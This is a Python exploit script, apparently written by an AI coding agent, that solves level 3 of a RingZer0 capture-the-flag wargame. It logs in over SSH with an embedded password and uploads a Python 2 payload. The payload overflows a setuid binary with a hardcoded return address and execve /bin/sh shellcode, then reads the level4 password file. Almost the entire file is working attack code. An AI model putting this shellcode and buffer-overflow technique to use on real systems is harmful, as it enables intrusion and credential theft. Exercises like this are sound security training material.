#!/usr/bin/env python3
import os
import re
import secrets
import sys
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10080
LEVEL3_PASSWORD = os.environ.get("LEVEL3_PASSWORD", "b130hOOfGftXUfmRZlgD")
NONCE = os.environ.get("VERIFY_NONCE") or ("LOCAL-" + secrets.token_hex(4))

REMOTE = r'''#!/usr/bin/python2
import os, pty, re, select, struct, subprocess, sys, time

nonce = os.environ.get("VERIFY_NONCE", "manual")
ret = 0xbffff980
sc = "\x31\xc9\xf7\xe1\xb0\x0b\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xcd\x80"
arg1 = "A" * 15 + struct.pack("<I", ret) + "A" * (125 - 19)
arg2 = "\x90" * 100 + sc + "B" * (128 - 100 - len(sc))
master, slave = pty.openpty()
p = subprocess.Popen(["/levels/level3", arg1, arg2], stdin=slave, stdout=slave, stderr=slave, close_fds=True)
os.close(slave)
chunks = []

def read_until(deadline):
    while time.time() < deadline:
        r, _, _ = select.select([master], [], [], 0.03)
        if not r:
            continue
        try:
            d = os.read(master, 4096)
        except OSError:
            break
        if not d:
            break
        chunks.append(d)

read_until(time.time() + 0.25)
try:
    os.write(master, "printf 'REMOTE_NONCE:%s\\n'\nwhoami\ncat /home/level4/.pass\nexit\n" % nonce)
except OSError:
    pass
read_until(time.time() + 1.0)
try:
    p.terminate()
except Exception:
    pass
try:
    os.close(master)
except Exception:
    pass
text = "".join(chunks)
sys.stdout.write("LOCAL_NONCE:%s\n" % nonce)
sys.stdout.write(text)
if "REMOTE_NONCE:%s" % nonce not in text or "level4" not in text:
    sys.exit(1)
m = re.search(r"(?m)(?:^|[$#] )([A-Za-z0-9]{16,64})\s*$", text)
if not m:
    sys.exit(1)
print("CANDIDATE:%s" % m.group(1))
sys.exit(0)
'''


def main():
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, port=PORT, username="level3", password=LEVEL3_PASSWORD, timeout=12)
    path = "/tmp/codex_l3_final_%d.py" % int(time.time())
    cmd = "cat > %s <<'PY'\n%s\nPY\nVERIFY_NONCE=%s /usr/bin/python2 %s; rc=$?; rm -f %s; exit $rc" % (
        path,
        REMOTE,
        NONCE,
        path,
        path,
    )
    _, stdout, stderr = c.exec_command(cmd, timeout=30)
    out = stdout.read().decode("latin-1", "replace")
    err = stderr.read().decode("latin-1", "replace")
    rc = stdout.channel.recv_exit_status()
    print(out, end="" if out.endswith("\n") else "\n")
    if err:
        print("STDERR:")
        print(err, end="" if err.endswith("\n") else "\n")
    c.close()
    return rc


if __name__ == "__main__":
    sys.exit(main())
